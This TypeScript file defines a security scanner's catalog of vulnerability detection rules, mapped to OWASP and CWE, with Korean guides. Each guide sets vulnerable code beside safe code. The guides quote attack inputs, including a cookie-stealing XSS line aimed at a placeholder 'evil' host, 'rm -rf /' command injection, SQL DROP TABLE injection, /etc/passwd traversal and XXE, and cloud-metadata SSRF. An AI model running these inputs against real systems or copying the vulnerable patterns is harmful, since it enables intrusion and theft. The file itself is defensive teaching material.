/**
 * 탐지 규칙 카탈로그 (코드 분석 16종 + 의존성 2종, OWASP Top 10 2021 매핑).
 * 규칙은 런타임에 바뀌지 않으므로 DB 테이블 대신 코드 상수로 관리한다.
 */
import type { Language } from './languages.js';

export type Severity = 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';
export const SEVERITIES: readonly Severity[] = ['CRITICAL', 'HIGH', 'MEDIUM', 'LOW'];
export const SEVERITY_RANK: Record<Severity, number> = { CRITICAL: 0, HIGH: 1, MEDIUM: 2, LOW: 3 };

export type RuleCode =
  | 'VS-SQLI'
  | 'VS-NOSQL'
  | 'VS-CMDI'
  | 'VS-XSS'
  | 'VS-SECRET'
  | 'VS-PATH'
  | 'VS-SSRF'
  | 'VS-CRYPTO'
  | 'VS-DESER'
  | 'VS-CORS'
  | 'VS-JWT'
  | 'VS-REDIRECT'
  | 'VS-EVAL'
  | 'VS-XXE'
  | 'VS-CLIENT-SECRET'
  | 'VS-OPEN-ACCESS'
  | 'VS-VULN-DEP'
  | 'VS-UNKNOWN-PKG';

export type OwaspCategory = 'A01' | 'A02' | 'A03' | 'A04' | 'A05' | 'A06' | 'A07' | 'A08' | 'A09' | 'A10';

export const OWASP_NAMES: Record<OwaspCategory, string> = {
  A01: 'Broken Access Control',
  A02: 'Cryptographic Failures',
  A03: 'Injection',
  A04: 'Insecure Design',
  A05: 'Security Misconfiguration',
  A06: 'Vulnerable and Outdated Components',
  A07: 'Identification and Authentication Failures',
  A08: 'Software and Data Integrity Failures',
  A09: 'Security Logging and Monitoring Failures',
  A10: 'Server-Side Request Forgery',
};

export interface Rule {
  code: RuleCode;
  name: string;
  owasp: OwaspCategory;
  cwe: string;
  severity: Severity;
  languages: readonly Language[];
  description: string;
  guideMd: string;
  /**
   * 코드가 아니라 외부 데이터(OSV·npm 레지스트리)로 판정하는 규칙.
   * 오프라인 벤치마크로 잴 수 없고, AI 가 코드만 보고 판단할 수 없어 AI 검증도 하지 않는다.
   */
  external?: true;
}

/** JS 코드에 적용되는 규칙: JS/TS 파일과 HTML 안의 <script> */
const JS_TS: readonly Language[] = ['javascript', 'typescript', 'html'];

export const RULES: readonly Rule[] = [
  {
    code: 'VS-SQLI',
    name: 'SQL Injection',
    owasp: 'A03',
    cwe: 'CWE-89',
    severity: 'CRITICAL',
    languages: JS_TS,
    description:
      '사용자 입력이 문자열 결합으로 SQL 문에 들어가면 공격자가 쿼리 구조를 바꿔 데이터를 탈취·변조할 수 있습니다.',
    guideMd: `## 위험 시나리오
\`?id=1 OR 1=1\` 같은 입력으로 WHERE 조건을 무력화하거나, \`; DROP TABLE users\` 로 데이터를 삭제합니다.

## 취약한 코드
\`\`\`js
const rows = await db.query("SELECT * FROM users WHERE id = " + req.query.id);
\`\`\`

## 안전한 코드
\`\`\`js
const rows = await db.query('SELECT * FROM users WHERE id = $1', [req.query.id]);
\`\`\`

## 체크리스트
- 값은 항상 바인딩 파라미터(\`$1\`, \`?\`)로 전달한다.
- ORM의 \`$queryRawUnsafe\`, \`whereRaw\` 대신 태그드 템플릿(\`$queryRaw\`)·쿼리 빌더를 쓴다.
- 정렬 컬럼처럼 바인딩이 불가능한 부분은 허용 목록(allowlist)으로 검증한다.`,
  },
  {
    code: 'VS-NOSQL',
    name: 'NoSQL Injection',
    owasp: 'A03',
    cwe: 'CWE-943',
    severity: 'HIGH',
    languages: JS_TS,
    description:
      'MongoDB 조건에 요청 값을 그대로 넣거나 $where 에 문자열을 결합하면 연산자 주입·서버 측 JavaScript 실행으로 데이터를 우회 조회·변조할 수 있습니다.',
    guideMd: `## 위험 시나리오
JSON 본문 \`{"email": {"$ne": null}, "password": {"$ne": null}}\` 로 비밀번호 없이 로그인하거나,
\`$where\` 에 \`' || sleep(5000) || '\` 를 넣어 DB 서버에서 임의 JavaScript 를 실행합니다.

## 취약한 코드
\`\`\`js
const user = await User.findOne({ email: req.body.email, password: req.body.password });
orders.find({ $where: \`this.orderId === '\${req.params.id}'\` });
\`\`\`

## 안전한 코드
\`\`\`js
const { email } = LoginSchema.parse(req.body); // zod 로 문자열만 허용
const user = await User.findOne({ email: String(email) });
orders.find({ orderId: String(req.params.id) });
\`\`\`

## 체크리스트
- 조건 값은 스키마 검증(zod 등)이나 \`String()\`·\`Number()\` 로 원시 값만 허용한다.
- \`$where\`·\`mapReduce\` 처럼 서버에서 JavaScript 를 실행하는 연산자는 쓰지 않는다.
- Mongoose 는 \`sanitizeFilter\` 옵션이나 express-mongo-sanitize 로 \`$\` 로 시작하는 키를 제거한다.`,
  },
  {
    code: 'VS-CMDI',
    name: 'OS Command Injection',
    owasp: 'A03',
    cwe: 'CWE-78',
    severity: 'CRITICAL',
    languages: JS_TS,
    description: '셸을 거치는 명령 실행(exec 등)에 외부 입력이 섞이면 공격자가 임의 명령을 실행할 수 있습니다.',
    guideMd: `## 위험 시나리오
\`file=a.txt; rm -rf /\` 처럼 셸 메타문자로 추가 명령을 붙입니다.

## 취약한 코드
\`\`\`js
exec(\`convert \${req.query.file} out.png\`);
\`\`\`

## 안전한 코드
\`\`\`js
execFile('convert', [path.basename(req.query.file), 'out.png']);
\`\`\`

## 체크리스트
- \`exec\`/\`execSync\` 대신 인자 배열을 받는 \`execFile\`/\`spawn\`(shell: false)을 쓴다.
- 입력은 허용 목록으로 검증하고, 경로는 \`path.basename\` 등으로 정규화한다.`,
  },
  {
    code: 'VS-XSS',
    name: 'Cross-Site Scripting',
    owasp: 'A03',
    cwe: 'CWE-79',
    severity: 'HIGH',
    languages: JS_TS,
    description: '이스케이프하지 않은 입력을 HTML로 출력하면 피해자 브라우저에서 공격 스크립트가 실행됩니다.',
    guideMd: `## 위험 시나리오
\`?name=<script>fetch('//evil?c='+document.cookie)</script>\` 로 세션을 탈취합니다.

## 취약한 코드
\`\`\`js
res.send(\`<h1>안녕하세요 \${req.query.name}</h1>\`);
element.innerHTML = userInput;
link.href = params.get('next'); // 'javascript:alert(1)' 이면 클릭할 때 실행
\`\`\`

## 안전한 코드
\`\`\`js
res.send(\`<h1>안녕하세요 \${escapeHtml(req.query.name)}</h1>\`);
element.textContent = userInput;
link.href = '/posts/' + encodeURIComponent(id); // 앞부분(경로·스킴)을 고정
\`\`\`

## 체크리스트
- 템플릿 엔진의 자동 이스케이프를 끄지 않는다 (swig·nunjucks \`autoescape: false\`, Handlebars \`noEscape: true\` 금지).
- \`innerHTML\`, \`dangerouslySetInnerHTML\` 대신 \`textContent\`·JSX 바인딩을 쓴다.
- Angular 의 \`bypassSecurityTrustHtml\` 등은 정화를 끄므로 사용자 데이터에 쓰지 않는다.
- HTML을 꼭 넣어야 하면 DOMPurify 등으로 정화한다.
- 링크 주소에 입력을 넣을 때는 \`http:\`·\`https:\` 스킴만 허용한다 (\`javascript:\` 차단).
- \`onclick="…"\` 속성·\`setAttribute('onclick', …)\` 로 코드를 만들지 말고 \`addEventListener\` 를 쓴다.`,
  },
  {
    code: 'VS-SECRET',
    name: '하드코딩된 API Key·비밀번호',
    owasp: 'A07',
    cwe: 'CWE-798',
    severity: 'CRITICAL',
    languages: ['javascript', 'typescript', 'html', 'text'],
    description: '소스코드에 키·비밀번호를 직접 넣으면 저장소 유출만으로 계정과 인프라가 탈취됩니다.',
    guideMd: `## 위험 시나리오
공개 저장소·빌드 산출물·로그에 남은 키를 봇이 수 분 안에 수집해 악용합니다.

## 취약한 코드
\`\`\`js
const stripe = new Stripe('sk_live_...');
const DB_PASSWORD = 'admin1234!';
\`\`\`

## 안전한 코드
\`\`\`js
const stripe = new Stripe(process.env.STRIPE_SECRET_KEY);
\`\`\`

## 체크리스트
- 키는 환경 변수·시크릿 매니저(GitHub Secrets 등)로 주입하고 \`.env\` 는 커밋하지 않는다.
- 이미 커밋된 키는 **즉시 폐기(rotate)** 한다. 히스토리에서 지우는 것만으로는 부족하다.
- \`.env.example\` 에는 키 이름만 남긴다.`,
  },
  {
    code: 'VS-PATH',
    name: 'Path Traversal',
    owasp: 'A01',
    cwe: 'CWE-22',
    severity: 'HIGH',
    languages: JS_TS,
    description: '사용자 입력으로 파일 경로를 만들면 ../ 로 허용 범위 밖의 파일을 읽거나 덮어쓸 수 있습니다.',
    guideMd: `## 위험 시나리오
\`?file=../../etc/passwd\` 로 서버의 임의 파일을 읽습니다.

## 취약한 코드
\`\`\`js
res.sendFile(path.join(__dirname, 'uploads', req.query.file));
\`\`\`

## 안전한 코드
\`\`\`js
const base = path.resolve(__dirname, 'uploads');
const target = path.resolve(base, path.basename(req.query.file));
if (!target.startsWith(base + path.sep)) return res.sendStatus(400);
res.sendFile(target);
\`\`\`

## 체크리스트
- \`path.basename\` 또는 resolve 후 기준 디렉터리 접두어 검사를 한다.
- \`res.sendFile(name, { root })\` 처럼 루트를 고정하는 옵션을 쓴다.`,
  },
  {
    code: 'VS-SSRF',
    name: 'Server-Side Request Forgery',
    owasp: 'A10',
    cwe: 'CWE-918',
    severity: 'HIGH',
    languages: JS_TS,
    description: '사용자가 준 URL로 서버가 요청을 보내면 내부망·클라우드 메타데이터에 접근할 수 있습니다.',
    guideMd: `## 위험 시나리오
\`?url=http://169.254.169.254/latest/meta-data/\` 로 클라우드 자격 증명을 읽습니다.

## 취약한 코드
\`\`\`js
const r = await fetch(req.query.url);
\`\`\`

## 안전한 코드
\`\`\`js
const ALLOWED_HOSTS = new Set(['api.example.com']);
const url = new URL(req.query.url);
if (url.protocol !== 'https:' || !ALLOWED_HOSTS.has(url.hostname)) return res.sendStatus(400);
const r = await fetch(url, { redirect: 'error' });
\`\`\`

## 체크리스트
- 호스트 허용 목록을 쓰고, 사설·링크로컬 IP로 해석되는 주소는 막는다.
- 리다이렉트 추적을 끄거나 매 단계 다시 검증한다.`,
  },
  {
    code: 'VS-CRYPTO',
    name: '취약한 해시·암호 (MD5, SHA-1 등)',
    owasp: 'A02',
    cwe: 'CWE-327',
    severity: 'MEDIUM',
    languages: JS_TS,
    description: 'MD5·SHA-1·DES·RC4·ECB 모드는 충돌·복호화 공격에 취약해 보안 목적에 쓰면 안 됩니다.',
    guideMd: `## 위험 시나리오
MD5로 해시한 비밀번호는 GPU로 초당 수십억 번 대입해 복원됩니다.

## 취약한 코드
\`\`\`js
const hash = crypto.createHash('md5').update(password).digest('hex');
\`\`\`

## 안전한 코드
\`\`\`js
// 비밀번호: scrypt/argon2/bcrypt (솔트 + 높은 비용)
const hash = crypto.scryptSync(password, salt, 64);
// 무결성 확인: SHA-256 이상
const digest = crypto.createHash('sha256').update(data).digest('hex');
\`\`\`

## 체크리스트
- 비밀번호는 전용 KDF(argon2id, scrypt, bcrypt)로 저장한다.
- 대칭 암호는 AES-256-GCM 처럼 인증 암호화 모드를 쓴다.`,
  },
  {
    code: 'VS-DESER',
    name: '안전하지 않은 역직렬화',
    owasp: 'A08',
    cwe: 'CWE-502',
    severity: 'HIGH',
    languages: JS_TS,
    description: '함수까지 복원하는 직렬화 라이브러리로 외부 데이터를 역직렬화하면 원격 코드 실행으로 이어집니다.',
    guideMd: `## 위험 시나리오
node-serialize 의 \`_$$ND_FUNC$$_\` 페이로드로 역직렬화 즉시 명령이 실행됩니다.

## 취약한 코드
\`\`\`js
const obj = serialize.unserialize(req.cookies.profile);
\`\`\`

## 안전한 코드
\`\`\`js
const obj = ProfileSchema.parse(JSON.parse(req.cookies.profile)); // 데이터만 복원 + 스키마 검증
\`\`\`

## 체크리스트
- 데이터 교환은 JSON 으로 하고 스키마(zod 등)로 검증한다.
- YAML 은 안전 스키마(js-yaml v4 의 \`load\`)만 쓰고 \`unsafeLoad\` 는 금지한다.`,
  },
  {
    code: 'VS-CORS',
    name: '모든 출처 허용 CORS 설정',
    owasp: 'A05',
    cwe: 'CWE-942',
    severity: 'MEDIUM',
    languages: JS_TS,
    description:
      'Access-Control-Allow-Origin 을 * 로 열거나 요청 Origin 을 그대로 반사하면 다른 사이트가 API 응답을 읽을 수 있습니다.',
    guideMd: `## 위험 시나리오
악성 사이트가 로그인한 사용자의 브라우저로 API를 호출해 개인정보를 읽어 갑니다.

## 취약한 코드
\`\`\`js
app.use(cors());                                  // origin: *
app.use(cors({ origin: true, credentials: true })); // 모든 Origin 반사 + 쿠키
\`\`\`

## 안전한 코드
\`\`\`js
app.use(cors({ origin: ['https://app.example.com'], credentials: true }));
\`\`\`

## 체크리스트
- 허용할 출처를 명시적 목록으로 관리한다.
- 쿠키 인증(credentials)과 와일드카드·반사를 함께 쓰지 않는다.`,
  },
  {
    code: 'VS-JWT',
    name: 'JWT 서명 미검증·none 알고리즘 허용',
    owasp: 'A07',
    cwe: 'CWE-347',
    severity: 'HIGH',
    languages: JS_TS,
    description: '서명 검증 없이 JWT 를 해석하거나 none 알고리즘을 허용하면 누구나 토큰을 위조할 수 있습니다.',
    guideMd: `## 위험 시나리오
\`{"alg":"none"}\` 헤더로 서명 없는 관리자 토큰을 만들어 인증을 우회합니다.

## 취약한 코드
\`\`\`js
const user = jwt.decode(token);                       // 서명 검증 없음
jwt.verify(token, key, { algorithms: ['none', 'HS256'] });
\`\`\`

## 안전한 코드
\`\`\`js
const user = jwt.verify(token, process.env.JWT_SECRET, { algorithms: ['HS256'] });
\`\`\`

## 체크리스트
- 인증에는 항상 \`verify\` 를 쓰고 허용 알고리즘을 명시한다.
- 공개 키로 검증할 때는 \`algorithms: ['RS256']\` 처럼 고정해 RS256↔HS256 혼동 공격을 막는다.
- \`express-jwt\` 는 \`algorithms\` 옵션이 필수인 최신 버전을, \`jws.verify\` 는 알고리즘 인자를 넣는 형태를 쓴다.
- \`ignoreExpiration\` 은 끄지 않는다.`,
  },
  {
    code: 'VS-REDIRECT',
    name: 'Open Redirect',
    owasp: 'A01',
    cwe: 'CWE-601',
    severity: 'MEDIUM',
    languages: JS_TS,
    description: '검증하지 않은 URL 로 리다이렉트하면 피싱 사이트로 사용자를 보내는 데 악용됩니다.',
    guideMd: `## 위험 시나리오
\`/login?next=https://evil.example\` 링크로 로그인 직후 피싱 페이지로 보냅니다.

## 취약한 코드
\`\`\`js
res.redirect(req.query.next);
\`\`\`

## 안전한 코드
\`\`\`js
// URL 파서로 해석해 이 사이트 안의 경로만 허용한다
const APP_ORIGIN = 'https://app.example.com';
const target = new URL(String(req.query.next ?? '/'), APP_ORIGIN);
res.redirect(target.origin === APP_ORIGIN ? target.pathname + target.search : '/');
\`\`\`

## 체크리스트
- 같은 사이트 경로만 허용하거나 목적지 허용 목록을 쓴다.
- \`next.startsWith('/')\` 같은 문자열 검사 대신 URL 파서로 해석한 출처(origin)를 비교한다. \`//evil.com\`, \`/\\evil.com\`, \`/<탭>/evil.com\` 은 \`/\` 로 시작해도 브라우저가 다른 사이트로 이동한다.`,
  },
  {
    code: 'VS-EVAL',
    name: 'eval 등 동적 코드 실행',
    owasp: 'A03',
    cwe: 'CWE-95',
    severity: 'HIGH',
    languages: JS_TS,
    description: 'eval·new Function·vm 으로 동적 문자열을 실행하면 입력이 코드로 해석되어 임의 코드 실행이 가능합니다.',
    guideMd: `## 위험 시나리오
\`?expr=require('child_process').execSync('id')\` 로 서버에서 명령을 실행합니다.

## 취약한 코드
\`\`\`js
const result = eval(req.body.expression);
\`\`\`

## 안전한 코드
\`\`\`js
const data = JSON.parse(req.body.json);           // 데이터는 JSON.parse
const result = evaluate(req.body.expression);     // 수식은 전용 파서(mathjs 등)
\`\`\`

## 체크리스트
- \`eval\`, \`new Function\`, 문자열 \`setTimeout\` 을 쓰지 않는다.
- \`vm\` 모듈은 보안 경계가 아니므로 신뢰할 수 없는 코드를 실행하지 않는다.`,
  },
  {
    code: 'VS-XXE',
    name: 'XML External Entity (XXE)',
    owasp: 'A05',
    cwe: 'CWE-611',
    severity: 'HIGH',
    languages: JS_TS,
    description:
      'XML 파서가 외부 엔티티를 치환하면 업로드한 XML 의 <!ENTITY> 로 서버 파일(/etc/passwd 등)을 읽거나 내부망에 요청을 보낼 수 있습니다.',
    guideMd: `## 위험 시나리오
\`<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><name>&f;</name>\` 을 올리면 파싱 결과에 서버 파일 내용이 들어갑니다.

## 취약한 코드
\`\`\`js
const doc = libxmljs.parseXmlString(req.files.xml.data.toString(), { noent: true });
\`\`\`

## 안전한 코드
\`\`\`js
const doc = libxmljs.parseXmlString(req.files.xml.data.toString(), { noent: false, nonet: true });
// 또는 외부 엔티티를 지원하지 않는 파서(fast-xml-parser, xml2js)를 쓴다.
\`\`\`

## 체크리스트
- libxmljs 의 \`noent\`·\`dtdload\` 옵션을 켜지 않는다.
- 꼭 DTD 가 필요하면 \`nonet: true\` 로 네트워크 접근을 막고 입력 크기를 제한한다.
- 가능하면 JSON 처럼 엔티티가 없는 형식을 쓴다.`,
  },
  {
    code: 'VS-CLIENT-SECRET',
    name: '브라우저에 노출되는 서버 전용 키',
    owasp: 'A01',
    cwe: 'CWE-200',
    severity: 'CRITICAL',
    languages: [...JS_TS, 'text'],
    description:
      'NEXT_PUBLIC_·VITE_ 같은 공개 접두사를 붙인 비밀 키나 dangerouslyAllowBrowser 로 브라우저에서 쓰는 AI 키는 빌드 결과에 그대로 들어가 방문자 누구나 꺼내 쓸 수 있습니다.',
    guideMd: `## 위험 시나리오
개발자 도구에서 번들을 열어 \`sk-...\`·\`service_role\` 키를 복사한 뒤, AI API 요금을 대신 쓰거나 RLS 를 우회해 Supabase 데이터를 모두 읽고 지웁니다. 공개 접두사가 붙은 값은 **빌드할 때 자바스크립트 파일에 문자열로 박히므로** .env 를 커밋하지 않아도 노출됩니다.

## 취약한 코드
\`\`\`js
// .env: NEXT_PUBLIC_OPENAI_API_KEY=sk-...   /   VITE_SUPABASE_SERVICE_ROLE_KEY=...
const openai = new OpenAI({ apiKey: process.env.NEXT_PUBLIC_OPENAI_API_KEY, dangerouslyAllowBrowser: true });
const admin = createClient(url, import.meta.env.VITE_SUPABASE_SERVICE_ROLE_KEY);
\`\`\`

## 안전한 코드
\`\`\`js
// app/api/chat/route.ts — 서버에서만 키를 쓰고, 브라우저는 이 API 를 호출한다
const openai = new OpenAI({ apiKey: process.env.OPENAI_API_KEY });
// 브라우저에는 공개용 키만 (RLS 로 보호)
const supabase = createClient(url, process.env.NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY);
\`\`\`

## 체크리스트
- 비밀 키(secret·service_role·AI API 키·DB 주소)에는 \`NEXT_PUBLIC_\`·\`VITE_\`·\`REACT_APP_\`·\`EXPO_PUBLIC_\` 접두사를 붙이지 않는다.
- AI SDK 의 \`dangerouslyAllowBrowser: true\` 를 쓰지 말고 서버 라우트를 거쳐 호출한다.
- 브라우저에는 Supabase anon·publishable 키, Stripe publishable 키처럼 공개용으로 만든 키만 둔다.
- 이미 배포했다면 키를 즉시 폐기·재발급한다 (번들·CDN 캐시에 남아 있다).`,
  },
  {
    code: 'VS-OPEN-ACCESS',
    name: 'DB 접근 규칙 미설정 (Supabase RLS·Firebase 규칙)',
    owasp: 'A01',
    cwe: 'CWE-862',
    severity: 'CRITICAL',
    languages: ['text'],
    description:
      'Supabase 테이블에 RLS 를 켜지 않거나 using (true) 정책을 두면, 또는 Firebase 규칙을 if true·테스트 모드로 두면 브라우저에 공개된 키만으로 누구나 전체 데이터를 읽고 고칠 수 있습니다.',
    guideMd: `## 위험 시나리오
앱 번들에 들어 있는 Supabase anon 키나 Firebase 설정으로 REST API 를 직접 호출해 다른 사용자의 개인정보를 내려받고, 데이터를 바꾸거나 지웁니다. 화면에서 막아 둔 기능도 DB 규칙이 열려 있으면 소용없습니다.

## 취약한 코드
\`\`\`sql
create table public.profiles (id uuid primary key, email text, phone text);  -- RLS 미설정
create policy "anyone can update" on posts for update using (true);
\`\`\`
\`\`\`
// firestore.rules
match /{document=**} { allow read, write: if true; }
match /{document=**} { allow read, write: if request.time < timestamp.date(2026, 12, 1); } // 테스트 모드
\`\`\`

## 안전한 코드
\`\`\`sql
alter table public.profiles enable row level security;
create policy "본인 프로필만 조회" on profiles for select to authenticated using ((select auth.uid()) = id);
create policy "본인 글만 수정" on posts for update to authenticated using ((select auth.uid()) = user_id);
\`\`\`
\`\`\`
// firestore.rules
match /users/{userId} { allow read, write: if request.auth != null && request.auth.uid == userId; }
\`\`\`

## 체크리스트
- Supabase 의 public 스키마 테이블은 만들 때 바로 \`enable row level security\` 를 켠다.
- 수정·삭제 정책은 \`using (true)\` 대신 행 소유자 조건(\`auth.uid() = user_id\`)으로 좁힌다.
- Firebase 는 \`if true\`·테스트 모드(\`request.time <\`) 규칙을 배포하지 않고, \`request.auth.uid\` 로 본인 데이터만 허용한다.
- \`request.auth != null\` 만으로는 "로그인한 아무나" 모든 데이터에 접근할 수 있다.
- Realtime Database 는 루트의 \`.read\`·\`.write\` 를 \`true\` 로 두지 않는다 (아래 경로 전체에 적용된다).`,
  },
  {
    code: 'VS-VULN-DEP',
    name: '알려진 취약점이 있는 의존성',
    owasp: 'A06',
    cwe: 'CWE-1395',
    severity: 'HIGH',
    languages: ['text'],
    external: true,
    description:
      'package.json 의 의존성 버전에 공개된 취약점(CVE·GHSA)이 있습니다. AI 가 예전 학습 데이터로 오래된 버전을 추천하는 경우가 많습니다.',
    guideMd: `## 위험 시나리오
취약한 버전의 라이브러리(예: 프로토타입 오염이 있는 lodash, 경로 조작이 있는 구버전 프레임워크)를 그대로 쓰면, 내 코드가 안전해도 라이브러리의 공개된 공격 방법으로 서버가 뚫립니다.

## 취약한 코드
\`\`\`json
{ "dependencies": { "lodash": "4.17.15" } }
\`\`\`

## 안전한 코드
\`\`\`json
{ "dependencies": { "lodash": "^4.17.21" } }
\`\`\`

## 체크리스트
- 안내한 수정 버전 이상으로 올리고 \`package-lock.json\` 을 다시 만든다 (\`npm install lodash@^4.17.21\`).
- \`npm audit\` 로 하위(간접) 의존성까지 확인한다. VibeSec 은 package.json 에 적힌 직접 의존성만 본다.
- 수정 버전이 없으면 대체 패키지를 쓰거나 취약한 기능을 쓰지 않도록 막는다.
- Dependabot·Renovate 로 버전 업데이트를 자동화한다.`,
  },
  {
    code: 'VS-UNKNOWN-PKG',
    name: '존재하지 않거나 의심스러운 패키지',
    owasp: 'A08',
    cwe: 'CWE-829',
    severity: 'HIGH',
    languages: ['text'],
    external: true,
    description:
      'npm 레지스트리에 없는 패키지(AI 가 지어낸 이름)나 갓 올라온 저인기 패키지입니다. 공격자는 AI 가 자주 지어내는 이름을 미리 등록해 악성 코드를 심습니다(슬롭스쿼팅).',
    guideMd: `## 위험 시나리오
AI 가 추천한 \`react-auth-helper-pro\` 같은 그럴듯한 이름이 실제로는 없는 패키지인데, 공격자가 그 이름으로 악성 패키지를 올려 두면 \`npm install\` 때 설치 스크립트가 실행되어 키·쿠키를 훔쳐 갑니다.

## 취약한 코드
\`\`\`json
{ "dependencies": { "express-session-secure-store": "^1.0.0" } }
\`\`\`

## 안전한 코드
\`\`\`json
{ "dependencies": { "express-session": "^1.18.1", "connect-redis": "^8.0.0" } }
\`\`\`

## 체크리스트
- AI 가 추천한 패키지는 설치 전에 npm 페이지에서 다운로드 수·저장소·관리자·생성일을 확인한다.
- 이름이 유명 패키지와 비슷하지만 다른 경우(오타·접미사)를 특히 조심한다.
- 사내 패키지는 스코프(\`@회사/\`)를 쓰고 \`.npmrc\` 로 사내 레지스트리를 고정한다.
- CI 에서는 \`npm ci --ignore-scripts\` 로 설치 스크립트 실행을 막는 것을 검토한다.`,
  },
];

/** 공개 API·프런트엔드 가이드가 쓰는 규칙 정보 */
export const toPublicRule = (rule: Rule) => ({
  code: rule.code,
  name: rule.name,
  owasp: rule.owasp,
  owaspName: OWASP_NAMES[rule.owasp],
  cwe: rule.cwe,
  severity: rule.severity,
  languages: [...rule.languages],
  description: rule.description,
});

/**
 * 프런트엔드가 보안 가이드를 빌드 때 HTML 로 렌더링하는 데 쓰는 규칙 카탈로그(JSON).
 * scripts/export-rules.ts 가 frontend/src/generated/rules.json 으로 쓰고, 테스트가 최신인지 확인한다.
 */
export const serializeRuleCatalog = (): string => {
  const json = JSON.stringify(
    RULES.map((rule) => ({ ...toPublicRule(rule), guideMd: rule.guideMd })),
    null,
    2,
  );
  // 프런트엔드 Biome 포맷과 같게 짧은 문자열 배열(languages)은 한 줄로 쓴다
  return `${json.replace(
    /\[\n\s+("[^"\n]*"(?:,\n\s+"[^"\n]*")*)\n\s+\]/g,
    (_, items: string) => `[${items.split(/,\n\s+/).join(', ')}]`,
  )}\n`;
};

const RULES_BY_CODE = new Map<string, Rule>(RULES.map((rule) => [rule.code, rule]));

export function findRule(code: string): Rule | undefined {
  return RULES_BY_CODE.get(code);
}

export function getRule(code: RuleCode): Rule {
  const rule = RULES_BY_CODE.get(code);
  if (!rule) throw new Error(`알 수 없는 규칙: ${code}`);
  return rule;
}

export function ruleCodesForOwasp(owasp: string): RuleCode[] {
  return RULES.filter((r) => r.owasp === owasp).map((r) => r.code);
}
